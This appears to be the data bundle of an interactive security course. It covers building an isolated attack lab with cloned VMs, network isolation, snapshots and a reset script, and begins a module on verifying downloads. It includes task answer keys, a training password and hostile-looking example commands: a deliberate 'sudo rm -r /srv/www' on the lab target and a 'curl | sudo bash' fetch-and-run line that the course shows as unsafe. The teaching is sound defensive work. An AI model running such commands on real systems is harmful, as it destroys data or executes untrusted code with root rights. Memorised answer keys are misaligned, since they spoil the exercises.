attack01 acpipowerbutton</code>."},{k:"if",cond:"vmis(base-linux, mem, 4096)",html:"You have changed the golden image instead of the clone. Set it back to 2048."}],hints:["In the window: Settings, System. In the terminal: <code>slipway modifyvm</code>.","The options are <code>--memory</code> (in MB) and <code>--cpus</code>.","<code>slipway modifyvm attack01 --memory=4096 --cpus=2</code>"],learnHtml:"The image is small, so that it fits everywhere. The attack machine needs more, as in your plan.",answer:{cmds:["slipway modifyvm attack01 --memory=4096 --cpus=2"]},titleHtml:"Give <code>attack01</code> 4096 MB of memory and 2 processors"},{id:"cards",title:"Give it two network cards: the first one **host-only**, the second one **NAT**",type:"simulated_state",condition:"vmLike(attack01, nics.0.mode, /hostonly/) && vmLike(attack01, nics.1.mode, /nat/)",see:{t:"Network cards",id:"s-network-cards"},near:[{k:"if",cond:"vmLike(attack01, nics.0.mode, /nat/) && vmLike(attack01, nics.1.mode, /hostonly/)",html:"Both are there, but the other way round. Host-only is the first card."},{k:"if",cond:"vmLike(attack01, nics.0.mode, /hostonly/)",html:"The first card is right. Now the second one, with <code>--nic2=nat</code>."}],hints:["The options of <code>slipway modifyvm</code> are called <code>--nic1</code> and <code>--nic2</code>.","The kinds are <code>hostonly</code> and <code>nat</code>.","<code>slipway modifyvm attack01 --nic1=hostonly --nic2=nat</code>"],learnHtml:"Card 1 leads to the targets, card 2 to the internet, for updates only. The order matters, because you will look for the address of the first one.",answer:{cmds:["slipway modifyvm attack01 --nic1=hostonly --nic2=nat"]},titleHtml:"Give it two network cards: the first one <strong>host-only</strong>, the second one <strong>NAT</strong>"},{id:"lock",title:"`web-old` stands in the network of the office, because its card is bridged. Attach it to the host-only network, before anybody starts it",type:"simulated_state",condition:"vmLike(web-old, nics.0.mode, /hostonly/) && vmis(web-old, nics.length, 1)",see:{t:"Network cards",id:"s-network-cards"},near:[{k:"if",cond:"vmLike(web-old, nics.0.mode, /nat/)",html:"With NAT, nobody comes in, but the target can go out, even into the office. Take <code>hostonly</code>."},{k:"if",cond:"vmLike(web-old, nics.0.mode, /intnet/)",html:"Internal is safe as well. But attack01 has its first card in the host-only network, so take that."},{k:"if",cond:"vmis(web-old, nics.length, 2)",html:"A target needs one card only. Remove the second one with <code>--nic2=none</code>."}],hints:["It is one card and one word.","<code>slipway modifyvm</code> again, this time for web-old.","<code>slipway modifyvm web-old --nic1=hostonly</code>"],learnHtml:"Somebody has given you a machine that is weak on purpose, and its card is <strong>bridged</strong>. If you started it now, everybody in the office could reach it.",answer:{cmds:["slipway modifyvm web-old --nic1=hostonly"]},titleHtml:"<code>web-old</code> stands in the network of the office, because its card is bridged. Attach it to the host-only network, before anybody starts it"},{id:"start",title:"Start both machines, without a window",type:"simulated_state",condition:"vmup(attack01) && vmup(web-old) && vmLike(web-old, nics.0.mode, /hostonly/)",see:{t:"Prove it",id:"s-prove-it"},near:[{k:"if",cond:"vmup(attack01) && !vmup(web-old)",html:"attack01 is running. Now start web-old."}],hints:["One command can start several machines.","The option is <code>--type=headless</code>.","<code>slipway startvm attack01 web-old --type=headless</code>"],learnHtml:"<strong>Headless</strong> means without a screen. That is how servers run, and it saves memory.",answer:{cmds:["slipway startvm attack01 web-old --type=headless"]},titleHtml:"Start both machines, without a window"},{id:"name",title:"The clone is a twin of `base-linux`. Sign in with ssh, give it the host name `attack01` as in module 7, and then SSH **host keys** of its own",detail:"Its address: `slipway guestproperty get attack01 /VirtualBox/GuestInfo/Net/0/V4/IP`. User `learner`, password `shellschool`. In the clone: delete `/etc/ssh/ssh_host_*`, then `sudo ssh-keygen -A`.",type:"simulated_state",condition:"vmhost(attack01, attack01) && ownkeys(attack01, base-linux)",see:{t:"Clones are twins",id:"s-clones-are-twins"},near:[{k:"if",cond:"vmhost(attack01, attack01) && !ownkeys(attack01, base-linux)",html:"The name is right. The host keys are still those of base-linux: <code>sudo rm /etc/ssh/ssh_host_*</code>, then <code>sudo ssh-keygen -A</code>, both inside attack01."},{k:"if",cond:"vmhost(web-old, attack01)",html:"That was the other machine. Give web-old its name back, and take the address of attack01."},{k:"cmd",re:"^sudo hostnamectl set-hostname attack01$",fl:"",html:"If this ran on kestrel and not in the clone, look at the prompt: it shows on which computer you are. Set kestrel back, sign in with <code>ssh</code>, and try again."}],hints:["First the address: <code>slipway guestproperty get attack01 /VirtualBox/GuestInfo/Net/0/V4/IP</code>. Then <code>ssh learner@</code> and this address.","Say yes to the fingerprint. The password is shellschool. Inside, use <code>sudo hostnamectl set-hostname</code>.","<code>ssh learner@192.168.56.102</code>. There: <code>sudo hostnamectl set-hostname attack01</code>, <code>sudo rm /etc/ssh/ssh_host_*</code>, <code>sudo ssh-keygen -A</code>, <code>exit</code>. Then on kestrel: <code>ssh-keygen -R 192.168.56.102</code>"],learnHtml:"You know the host name from module 7. The clone also shares the <strong>host keys</strong> of its parent, and with these it proves who it is. After the change, <code>ssh</code> on kestrel warns you, because the machine really has a new key.",answer:{cmds:["ssh learner@192.168.56.102","sudo hostnamectl set-hostname attack01","sudo rm /etc/ssh/ssh_host_ed25519_key /etc/ssh/ssh_host_ed25519_key.pub","sudo ssh-keygen -A","exit","ssh-keygen -R 192.168.56.102"]},titleHtml:"The clone is a twin of <code>base-linux</code>. Sign in with ssh, give it the host name <code>attack01</code> as in module 7, and then SSH <strong>host keys</strong> of its own",detailHtml:"Its address: <code>slipway guestproperty get attack01 /VirtualBox/GuestInfo/Net/0/V4/IP</code>. User <code>learner</code>, password <code>shellschool</code>. In the clone: delete <code>/etc/ssh/ssh_host_*</code>, then <code>sudo ssh-keygen -A</code>."},{id:"word",title:"Now from **inside** `attack01`: read the page of `web-old` with `curl`. What is the word of the day?",type:"answer_submitted",prompt:"Word",accept:["LIGHTSHIP"],see:{t:"Prove it",id:"s-prove-it"},near:[],hints:["If ssh says REMOTE HOST IDENTIFICATION HAS CHANGED, that is your own new host key: <code>ssh-keygen -R 192.168.56.102</code> forgets the old one.","You need the address of <code>web-old</code>. On kestrel, ask for it with <code>slipway guestproperty get web-old /VirtualBox/GuestInfo/Net/0/V4/IP</code>.","Sign in to attack01, and use <code>curl http://192.168.56.110</code> there. Or do both in one line: <code>ssh learner@192.168.56.102 curl -s http://192.168.56.110</code>","The page says that the word of the day is <strong>LIGHTSHIP</strong>."],learnHtml:"The first proof: the attack machine reaches the target. Do it from the inside, because that is where you will work.",answer:{v:"LIGHTSHIP"},titleHtml:"Now from <strong>inside</strong> <code>attack01</code>: read the page of <code>web-old</code> with <code>curl</code>. What is the word of the day?"},{id:"noway",title:"And the proof for the other direction: sign in to `web-old`, and try to reach `web01` of the office (`10.20.4.20`) or the internet (`192.0.2.80`) with `ping -c 1`",type:"simulated_state",condition:"tried(/ping .*(192\\.0\\.2\\.80|10\\.20\\.4\\.20)/) && cannotreach(web-old, internet) && cannotreach(web-old, office) && canreach(attack01, web-old)",see:{t:"Prove it",id:"s-prove-it"},near:[{k:"if",cond:"canreach(web-old, internet)",html:"It gets out! Look at its cards once more: only one, and host-only."}],hints:["Sign in to web-old: <code>ssh learner@192.168.56.110</code>.","Try <code>ping -c 1 192.0.2.80</code>. &quot;Network is unreachable&quot; is the answer that you want to see.","<code>ssh learner@192.168.56.110</code>, then <code>ping -c 1 192.0.2.80</code>, then <code>exit</code>"],learnHtml:"The second proof is a test that <strong>must fail</strong>. People like to forget it, because a failure does not feel like a success.",answer:{cmds:["ssh learner@192.168.56.110","ping -c 1 192.0.2.80","exit"]},titleHtml:"And the proof for the other direction: sign in to <code>web-old</code>, and try to reach <code>web01</code> of the office (<code>10.20.4.20</code>) or the internet (<code>192.0.2.80</code>) with <code>ping -c 1</code>"},{id:"clean",title:"Everything works. Take a snapshot of **both** machines, called `clean`",type:"simulated_state",condition:"vmsnap(attack01, clean) && vmsnap(web-old, clean) && vmLike(web-old, nics.0.mode, /hostonly/)",see:{t:"A snapshot before every exercise",id:"s-a-snapshot-before-every-exercise"},near:[{k:"if",cond:"vmsnap(attack01, clean) && !vmsnap(web-old, clean)",html:"attack01 has one. web-old needs it, too."},{k:"if",cond:"vmsnap(web-old, clean) && !vmsnap(attack01, clean)",html:"web-old has one. attack01 needs it, too."}],hints:["<code>slipway snapshot NAME take clean</code>, for each of the two.","In the window: choose the machine, Snapshots, Take.","<code>slipway snapshot attack01 take clean</code> and <code>slipway snapshot web-old take clean</code>"],learnHtml:"Now the state is good, and you want to come back to it as often as you like. Machines that belong together get snapshots with the same name.",answer:{cmds:["slipway snapshot attack01 take clean","slipway snapshot web-old take clean"]},titleHtml:"Everything works. Take a snapshot of <strong>both</strong> machines, called <code>clean</code>"},{id:"reset",title:"Write a script `~/lab/reset-lab.sh`: for both machines, switch off, go back to `clean`, and start again. Then run it",detail:"A good test: delete `/srv/www` in `web-old` first. After the script, the page must be back.",type:"simulated_state",condition:`has(/home/learner/lab/reset-lab.sh, /snapshot\\s+.*restore\\s+["']?clean/) && has(/home/learner/lab/reset-lab.sh, /poweroff|acpipowerbutton/) && invm(web-old, /srv/www/index.html) && vmup(web-old) && vmup(attack01) && oncurrent(attack01, clean) && oncurrent(web-old, clean)`,see:{t:"One script to reset it all",id:"s-one-script-to-reset-it-all"},near:[{k:"cmd",re:"^\\.\\/reset-lab\\.sh|^~\\/lab\\/reset-lab\\.sh",fl:"",html:"If it says &quot;Permission denied&quot;, make it executable with <code>chmod +x</code>, or start it with <code>bash reset-lab.sh</code>."},{k:"if",cond:"gone(/srv/www)",html:"You have deleted <code>/srv/www</code> on kestrel, your own computer! Look at the prompt before you delete. Use the reset button of the lab."},{k:"if",cond:"exists(/home/learner/lab/reset-lab.sh) && noinvm(web-old, /srv/www/index.html)",html:"The script is there, but the website is still gone. Has it run without an error? A running machine must be switched off before <code>restore</code>."},{k:"if",cond:"exists(/home/learner/lab/reset-lab.sh) && invm(web-old, /srv/www/index.html) && !vmup(web-old)",html:"The machines are clean again. Let the script start them as well."}],hints:["The three steps: <code>slipway controlvm NAME poweroff</code>, <code>slipway snapshot NAME restore clean</code>, <code>slipway startvm NAME --type=headless</code>.","Put them into <code>for vm in attack01 web-old; do ... done</code>, and write <code>$vm</code> where the name was. Start it with <code>bash ~/lab/reset-lab.sh</code>.","<code>printf &#39;#!/bin/bash\\nfor vm in attack01 web-old; do\\n  slipway controlvm &quot;$vm&quot; poweroff\\n  slipway snapshot &quot;$vm&quot; restore clean\\n  slipway startvm &quot;$vm&quot; --type=headless\\ndone\\n&#39; &gt; ~/lab/reset-lab.sh</code>, then <code>bash ~/lab/reset-lab.sh</code>"],learnHtml:"Going back takes three commands for each machine, and a loop does it for both. From now on, a broken lab costs you ten seconds. So break something first: <code>ssh -t learner@192.168.56.110 sudo rm -r /srv/www</code>. The option <code>-t</code> gives sudo a terminal to ask for the password.",answer:{cmds:["ssh -t learner@192.168.56.110 sudo rm -r /srv/www",`printf '#!/bin/bash\\nfor vm in attack01 web-old; do\\n  slipway controlvm "$vm" poweroff\\n  slipway snapshot "$vm" restore clean\\n  slipway startvm "$vm" --type=headless\\ndone\\n' > ~/lab/reset-lab.sh`,"bash ~/lab/reset-lab.sh"]},titleHtml:"Write a script <code>~/lab/reset-lab.sh</code>: for both machines, switch off, go back to <code>clean</code>, and start again. Then run it",detailHtml:"A good test: delete <code>/srv/www</code> in <code>web-old</code> first. After the script, the page must be back."},{id:"tidy",title:"`web-older` keeps two snapshots that nobody can explain. Delete them, and keep `clean`",type:"simulated_state",condition:"vmsnap(web-older, clean) && vmsnaps(web-older, 1)",see:{t:"A snapshot before every exercise",id:"s-a-snapshot-before-every-exercise"},near:[{k:"if",cond:"nosnap(web-older, clean)",html:"<code>clean</code> was the one to keep. Use the reset button of the lab, or take a new one with this name."}],hints:["<code>slipway snapshot web-older list</code> shows all three.","The command is <code>slipway snapshot web-older delete NAME</code>.","<code>slipway snapshot web-older delete test-2</code> and <code>slipway snapshot web-older delete before-easter</code>"],learnHtml:"A snapshot costs disk for as long as it exists. &quot;before-easter&quot; of which year? If nobody knows, it goes. The machine itself does not change.",answer:{cmds:["slipway snapshot web-older delete test-2","slipway snapshot web-older delete before-easter"]},titleHtml:"<code>web-older</code> keeps two snapshots that nobody can explain. Delete them, and keep <code>clean</code>"},{id:"prep",title:"Make the golden image better, so that no future clone is a twin. Start `base-linux`, and in its window delete `/etc/ssh/ssh_host_*` and empty `/etc/machine-id`. Switch it off, and take the snapshot `fresh-2026-11-18`",type:"simulated_state",condition:"vmsnap(base-linux, fresh-2026-11-18) && noinvm(base-linux, /etc/ssh/ssh_host_ed25519_key) && vmfileLike(base-linux, /etc/machine-id, /^\\s*$/) && !vmup(base-linux)",see:{t:"Clones are twins",id:"s-clones-are-twins"},near:[{k:"if",cond:"gone(/etc/ssh/ssh_host_ed25519_key)",html:"You have deleted the host keys of kestrel, your own computer! <code>sudo ssh-keygen -A</code> makes new ones. Then do it in the window of base-linux."},{k:"if",cond:"nosnap(base-linux, fresh-2026-11-02)",html:"attack01 is a linked clone of the old snapshot, so that one must stay. Use the reset button of the lab."},{k:"if",cond:"vmup(base-linux) && noinvm(base-linux, /etc/ssh/ssh_host_ed25519_key)",html:"Clean. Now switch it off, and take the snapshot of the machine that is off."},{k:"if",cond:"vmsnap(base-linux, fresh-2026-11-18) && invm(base-linux, /etc/ssh/ssh_host_ed25519_key)",html:"The host keys are still in this state. Delete the snapshot, clean the machine, and take it again."}],hints:["<code>slipway startvm base-linux</code>, then work in its window. A machine behind NAT cannot be reached with ssh from kestrel.","In the window: <code>sudo rm /etc/ssh/ssh_host_*</code>, then <code>sudo truncate -s 0 /etc/machine-id</code>.","Back on kestrel: <code>slipway controlvm base-linux acpipowerbutton</code>, then <code>slipway snapshot base-linux take fresh-2026-11-18</code>"],learnHtml:"Whatever is unique must not be in the golden image at all. Then a clone cannot inherit it. The old snapshot stays, because <code>attack01</code> hangs on it.",answer:{steps:["Back on kestrel: <code>slipway controlvm base-linux acpipowerbutton</code>, then <code>slipway snapshot base-linux take fresh-2026-11-18</code>"]},titleHtml:"Make the golden image better, so that no future clone is a twin. Start <code>base-linux</code>, and in its window delete <code>/etc/ssh/ssh_host_*</code> and empty <code>/etc/machine-id</code>. Switch it off, and take the snapshot <code>fresh-2026-11-18</code>"}],flags:[],quiz:[{id:"q1",prompt:"What is a golden image?",options:["A copy of the most important machine, kept for emergencies only","A clean, updated machine from which all others are cloned","The first snapshot of every single machine"],correct:1,explanation:"Nobody works in it. When something new is needed for everybody, the image is updated once, and new clones have it.",promptHtml:"What is a golden image?",optionsHtml:["A copy of the most important machine, kept for emergencies only","A clean, updated machine from which all others are cloned","The first snapshot of every single machine"],explHtml:"Nobody works in it. When something new is needed for everybody, the image is updated once, and new clones have it."},{id:"q2",prompt:"What happens to a linked clone when somebody deletes the golden image?",options:["It goes on working, but every start takes a bit longer","It loses its network cards","It becomes a full clone","It is broken, since most of its disk is gone"],correct:3,explanation:"A linked clone keeps only the differences. That is why it is small and quick to make, and why it needs its parent. For something that must live on its own, make a full clone.",promptHtml:"What happens to a linked clone when somebody deletes the golden image?",optionsHtml:["It goes on working, but every start takes a bit longer","It loses its network cards","It becomes a full clone","It is broken, since most of its disk is gone"],explHtml:"A linked clone keeps only the differences. That is why it is small and quick to make, and why it needs its parent. For something that must live on its own, make a full clone."},{id:"q3",prompt:"When do you take the snapshot `clean`?",options:["Every hour, as a backup","At the end of the exercise, together with all your results","After the machine works, and before the exercise"],correct:2,explanation:"It is the point to which you come back again and again. The results of an exercise belong into your notes, not into a snapshot.",promptHtml:"When do you take the snapshot <code>clean</code>?",optionsHtml:["Every hour, as a backup","At the end of the exercise, together with all your results","After the machine works, and before the exercise"],explHtml:"It is the point to which you come back again and again. The results of an exercise belong into your notes, not into a snapshot."},{id:"q4",prompt:"Why do you test that `web-old` cannot reach the office, although the settings say so?",options:["The ping switches the firewall on","A second adapter may have been forgotten, and only a test shows it","Because Slipway often shows settings that belong to another machine"],correct:1,explanation:"Trust in a wall comes from knocking on it. The same is true for firewalls, backups and alarms.",promptHtml:"Why do you test that <code>web-old</code> cannot reach the office, although the settings say so?",optionsHtml:["The ping switches the firewall on","A second adapter may have been forgotten, and only a test shows it","Because Slipway often shows settings that belong to another machine"],explHtml:"Trust in a wall comes from knocking on it. The same is true for firewalls, backups and alarms."},{id:"q5",prompt:"Two clones of the same image have the same SSH host key. Why is that bad?",options:["They cannot be started at the same time on one computer","The disks of both are readable without a password","Whoever has one of them can pretend to be the other"],correct:2,explanation:"The host key is the identity card of a computer. After cloning, delete `/etc/ssh/ssh_host_*` and make new ones with `ssh-keygen -A`.",promptHtml:"Two clones of the same image have the same SSH host key. Why is that bad?",optionsHtml:["They cannot be started at the same time on one computer","The disks of both are readable without a password","Whoever has one of them can pretend to be the other"],explHtml:"The host key is the identity card of a computer. After cloning, delete <code>/etc/ssh/ssh_host_*</code> and make new ones with <code>ssh-keygen -A</code>."}],groups:[{title:"From one image",checks:["golden","clone","size"]},{title:"The network",checks:["cards","lock","start","name","word","noway"]},{title:"Exercise and reset",checks:["clean","reset","tidy"]},{title:"Better for next time",checks:["prep"]}],walk:`<ol>
<li>List the snapshots of <code>base-linux</code>.</li>
<li><code>slipway clonevm</code> with <code>--options=link</code>.</li>
<li><code>slipway modifyvm</code> for memory and processors.</li>
<li>The same command with <code>--nic1</code> and <code>--nic2</code>.</li>
<li><code>web-old</code> gets <code>--nic1=hostonly</code>.</li>
<li>Start both with <code>slipway startvm</code>.</li>
<li>Sign in with <code>ssh</code>: host name, new host keys. Then <code>ssh-keygen -R</code> on kestrel.</li>
<li>From <code>attack01</code>: <code>curl</code> the address of <code>web-old</code>.</li>
<li>From <code>web-old</code>: a <code>ping</code> that must fail.</li>
<li>Snapshot <code>clean</code> for both.</li>
<li>Delete <code>/srv/www</code> in <code>web-old</code>, then write and run <code>reset-lab.sh</code>.</li>
<li>Delete the two old snapshots of <code>web-older</code>.</li>
<li>Clean <code>base-linux</code>, and take a new snapshot with the date.</li>
</ol>
`,lessonHtml:`<p>The plan is ready, now build it. The difference between a lab that you use for years and one that you throw away after a week is not the hardware. It is three habits: clone instead of install, prove instead of believe, and reset instead of repair.</p>
<h2 id="s-what-you-ll-learn">What you&#39;ll learn</h2>
<ul>
<li>How one golden image gives you as many machines as you want</li>
<li>How to give each machine an identity of its own</li>
<li>How to prove who can reach whom</li>
<li>How a snapshot and a small script reset the whole lab</li>
</ul>
<h2 id="s-the-golden-image">The golden image</h2>
<p>Installing a system takes half an hour, and every time you forget another detail. So do it once, properly: install, update, add your usual tools and settings, switch it off, take a snapshot. That machine is the <strong>golden image</strong>. Nobody works in it. Everything else is cloned from it.</p>
<p>From module 7 you know the <strong>full clone</strong>. The other kind, the <strong>linked clone</strong>, stores only the differences to its parent. It is made in a second and stays small, but it cannot live without the parent. Take it for a machine for one week or one client, and the full clone for a machine that you keep or give away.</p>
<pre><code class="language-bash">slipway clonevm base-linux --name=attack01 --register \\
        --snapshot=fresh-2026-11-02 --options=link
</code></pre>
<p>Slipway is an invented program. Its commands work like those of <code>VBoxManage</code> from VirtualBox, so you can use them there with small changes. In VirtualBox, the snapshot name of the golden image could contain the date as well. Do that: a name like <code>fresh-2026-11-02</code> still helps in a year, <code>test-2</code> does not.</p>
<p>Every month: start the golden image, install the updates, take a new snapshot with the date, and clone from that one in future.</p>
<h2 id="s-clones-are-twins">Clones are twins</h2>
<p>A clone is a copy, and a copy believes that it is the original. Change what must be unique:</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Thing</th>
<th>Where</th>
<th>How</th>
</tr>
</thead>
<tbody><tr>
<td>Host name</td>
<td><code>/etc/hostname</code></td>
<td><code>sudo hostnamectl set-hostname attack01</code></td>
</tr>
<tr>
<td>MAC address</td>
<td>in the hypervisor</td>
<td>a new one for each clone (Slipway does that by itself)</td>
</tr>
<tr>
<td>SSH host keys</td>
<td><code>/etc/ssh/ssh_host_*</code></td>
<td>delete them, then <code>sudo ssh-keygen -A</code></td>
</tr>
<tr>
<td>Machine ID</td>
<td><code>/etc/machine-id</code></td>
<td>empty the file, it is filled at the next start</td>
</tr>
</tbody></table></div>
<p>Two machines with the same <strong>host key</strong> cannot be told apart by <code>ssh</code>. Whoever has one of them can pretend to be the other. After you have made new ones, <code>ssh</code> warns you loudly that the identification has changed. This time you know why, and <code>ssh-keygen -R ADDRESS</code> forgets the old key. If you do <strong>not</strong> know why, stop.</p>
<p>It is better not to have the problem. Whatever must be unique does not belong into the golden image. Before you take its snapshot:</p>
<pre><code class="language-bash">sudo rm /etc/ssh/ssh_host_*
sudo truncate -s 0 /etc/machine-id
sudo poweroff
</code></pre>
<p>The machine ID comes back by itself at the next start. Host keys do not: run <code>sudo ssh-keygen -A</code> once in each new clone. Images for the cloud do it with a small program at the first start, <code>cloud-init</code>.</p>
<h2 id="s-network-cards">Network cards</h2>
<p>From your plan: the target gets one card, and it is host-only. The attack machine gets two.</p>
<pre><code class="language-bash">slipway modifyvm attack01 --memory=4096 --cpus=2 --nic1=hostonly --nic2=nat
slipway modifyvm web-old --nic1=hostonly
</code></pre>
<p>Memory, processors and the kind of a card can be changed while the machine is off. In the windows of Slipway you find the same under Settings, System and Settings, Network.</p>
<p>A machine that you have <strong>downloaded or got from somebody</strong> may bring its own settings: a bridged card, a shared folder, a password that everybody knows. Look at them before the first start, not after it. <code>slipway showvminfo web-old</code> prints them all.</p>
<h2 id="s-prove-it">Prove it</h2>
<p>Settings say what should be. A test says what is. Do both directions:</p>
<ol>
<li>The attack machine <strong>must</strong> reach the target: <code>curl http://192.168.56.110</code></li>
<li>The target <strong>must not</strong> get out: <code>ping -c 1 192.0.2.80</code>, and to the office or your home as well.</li>
</ol>
<p>A test that must fail is as valuable as a test that must work. If the second one succeeds, stop, and look for the forgotten card.</p>
<p>You can start machines without a window (<code>--type=headless</code>) and work with <code>ssh</code>. The hypervisor tells you the address:</p>
<pre><code class="language-bash">slipway startvm attack01 web-old --type=headless
slipway guestproperty get attack01 /VirtualBox/GuestInfo/Net/0/V4/IP
ssh learner@192.168.56.102
</code></pre>
<p><code>Net/0</code> is the first card. The command only works if the guest tools are installed in the machine.</p>
<h2 id="s-a-snapshot-before-every-exercise">A snapshot before every exercise</h2>
<p>An exercise leaves traces: accounts, changed files, a service that no longer starts. The next exercise then behaves differently, and you search for a mistake that is not yours. So:</p>
<ol>
<li>Build until everything works.</li>
<li>Take a snapshot of <strong>all</strong> machines that belong together, with the same name.</li>
<li>Do the exercise, and write down what you learned.</li>
<li>Go back to the snapshot. Do not repair.</li>
</ol>
<p>Why all of them? A Windows computer and its domain controller, for example, share secrets that change. If only one goes back in time, they no longer trust each other.</p>
<p>Snapshots are for days or weeks. Each one keeps a file that grows. An old one that nobody can explain is not a treasure, it is a full disk in the making. Deleting a snapshot does not change the machine: Slipway merges the differences.</p>
<p>And a snapshot is <strong>no backup</strong>. It lies on the same disk.</p>
<h2 id="s-one-script-to-reset-it-all">One script to reset it all</h2>
<p>What you do three times by hand, you do with a script the fourth time:</p>
<pre><code class="language-bash">#!/bin/bash
# back to the clean lab
for vm in attack01 web-old; do
  slipway controlvm &quot;$vm&quot; poweroff
  slipway snapshot &quot;$vm&quot; restore clean
  slipway startvm &quot;$vm&quot; --type=headless
done
</code></pre>
<p><code>controlvm poweroff</code> pulls the plug. That is fine here, because the disk is thrown away anyway.</p>
<p>People who do this on a larger scale describe their whole lab in a file and let a program build it. The tools are called Vagrant, Packer, Ansible or Terraform. The idea is the same as in your script, and you meet it again in lab 14.</p>
<h2 id="s-further-reading">Further reading</h2>
<ul>
<li><a href="https://www.virtualbox.org/manual/ch08.html" target="_blank" rel="noopener noreferrer">VirtualBox manual: VBoxManage</a></li>
<li><a href="https://csrc.nist.gov/pubs/sp/800/125/final" target="_blank" rel="noopener noreferrer">NIST SP 800-125, Guide to Security for Full Virtualization Technologies</a></li>
<li><a href="https://www.freedesktop.org/software/systemd/man/latest/machine-id.html" target="_blank" rel="noopener noreferrer">machine-id(5), what makes an installation unique</a></li>
</ul>
`,module:"32-toolkit"},{schema_version:1,id:"04-trusted-downloads",title:"Downloads that you can trust",summary:"Three mirrors, three valid checksums, and only one good file. Find it with signatures, add a package source with its key, and keep the system up to date.",track:"core",difficulty:"intermediate",estimated_minutes:50,tags:["supply chain","checksums","signatures","minisign","gpg","apt","updates"],objectives:["Explain what a checksum proves and what it does not","Verify a signature and read what was signed","Check a public key over a second way","Add a package source that is bound to one key"],standards:{mitre_attack:["T1195.002","T1553.006"],cwe:["CWE-494","CWE-347"],nist:["SP 800-218"],owasp:["A08:2021"]},lesson:"lesson.md",desktop:{machine:"linux",kits:["crypto","toolbox"],world:{admin:!0,host:"kestrel",ip:"10.30.2.23"},start:"/home/learner/downloads",apps:["terminal","casedesk","editor","files","guide"],open:["terminal"],banner:!1,notify:{title:"From Helen Carter",body:"We want to use anchor, a small program that checks certificate dates. Simon has downloaded it three times, from three mirrors. Please find out which file is the right one, before anybody unpacks it.",icon:"casedesk"},crypto:{make:[{gpgkey:"@tools",uid:"Harbour Tools Packages <packages@harbour-tools.example>",ago:700,pub:"/home/learner/keys/harbour-tools.asc"},{file:"/home/learner/keys/website.txt",content:`Harbour Tools: keys
===================

Packages for apt, fingerprint:
{{fpr @tools}}
`},{gpgkey:"@next",uid:"Harbour Tools Packages <packages@harbour-tools.example>",ago:9},{gpgkey:"@other",uid:"Harbour Tools Packages <packages@harbour-tools.example>",ago:4},{file:"/home/learner/keys/notice-1.txt",age:4,content:`URGENT! From 1 January 2027 our packages are signed with a new key. Add it today:
{{fpr @other}}
`},{gpgsig:"/home/learner/keys/notice-1.txt.asc",key:"@other",file:"/home/learner/keys/notice-1.txt",a:!0,ago:4},{file:"/home/learner/keys/notice-2.txt",age:8,content:`From 1 January 2027 our packages are signed with a new key. Until then, nothing changes.
This notice is signed with the old key. The new one has the fingerprint
{{fpr @next}}
`},{gpgsig:"/home/learner/keys/notice-2.txt.asc",key:"@tools",file:"/home/learner/keys/notice-2.txt",a:!0,ago:8}]},toolbox:{aptkey:"@tools",make:[{minikey:"@anchor",pub:"/home/learner/keys/anchor.pub",age:30},{minikey:"@fake"},{path:"/home/learner/keys/printed-manual.txt",text:`anchor manual, page 3
Our releases are signed with this minisign key:
{{minikey @anchor}}
`,age:300},{path:"/home/learner/keys/conference-slide.txt",text:`Slide 41, talk in Bristol, May 2026
minisign key: {{minikey @anchor}}
`,age:180},{path:"/home/learner/keys/forum-post.txt",text:`user hl_44: the key has changed, use this one now!!
{{minikey @fake}}
`,age:6},{into:"/home/learner/downloads/mirror-a/SHA256SUMS",line:"{{sha256 /home/learner/downloads/mirror-a/anchor-3.2.tar.gz}}  anchor-3.2.tar.gz"},{into:"/home/learner/downloads/mirror-b/SHA256SUMS",line:"{{sha256 /home/learner/downloads/mirror-b/anchor-3.2.tar.gz}}  anchor-3.2.tar.gz"},{into:"/home/learner/downloads/mirror-c/SHA256SUMS",line:"{{sha256 /home/learner/downloads/mirror-c/anchor-3.2.tar.gz}}  anchor-3.2.tar.gz"},{minisig:"/home/learner/downloads/mirror-a/SHA256SUMS.minisig",key:"@anchor",file:"/home/learner/downloads/mirror-a/SHA256SUMS",comment:"anchor 3.2, released 2026-10-30"},{minisig:"/home/learner/downloads/mirror-b/SHA256SUMS.minisig",key:"@anchor",file:"/home/learner/downloads/mirror-a/SHA256SUMS",comment:"anchor 3.2, released 2026-10-30"},{minisig:"/home/learner/downloads/mirror-c/SHA256SUMS.minisig",key:"@anchor",file:"/home/learner/downloads/mirror-c/SHA256SUMS",comment:"anchor 3.1, released 2025-04-02"}],decks:[{id:"trust",title:"Would you install it?",head:"Six ways to get a program",intro:"How much do you know about who made the file, and whether it was changed on the way?",choices:["Good","Only after checking","No"],cards:[{id:"apt",text:"`sudo apt install exiftool`, from the sources that came with your Ubuntu.",a:"Good",no:"Every package from these sources is covered by a signature that apt checks by itself. This is the best way that you have.",why:"The signature of the distribution covers it, and updates come by themselves."},{id:"sums",text:"A tar.gz from the website of the maker. The checksum stands on the same page.",a:"Only after checking",no:"The checksum shows that the download is complete. Whoever changes the file on that server can change the checksum as well. Look for a signature.",why:"Compare the checksum, and look for a signature and a key that you got another way."},{id:"pipe",text:"`curl -s https://get.fast-tool.example | sudo bash`",a:"No",no:"You give a stranger the rights of root, unseen, and you will never know what ran. If there is no other way: download it, read it, then run it without root.",why:"Download it, read it, and decide then."},{id:"video",text:"A link under a video: the paid version of a well-known tool, for free.",a:"No",no:"Cracked programs are the classic way to spread malware, and testers are a popular target. It is also a breach of the licence.",why:"Testers are attractive victims, because they hold the keys of many clients."},{id:"release",text:"A release on a code hosting site, signed with the key that you know from the last three versions.",a:"Good",no:"The same key as before, and a valid signature: that is as good as it gets outside of a distribution.",why:"The key has not changed, so the same people made it."},{id:"colleague",text:'A colleague sends you a program by chat. "Works great, I use it every day."',a:"Only after checking",no:"He means well. But he may have got it from a bad place, and his account may be used by somebody else.",why:"Ask where he got it, and get it from there 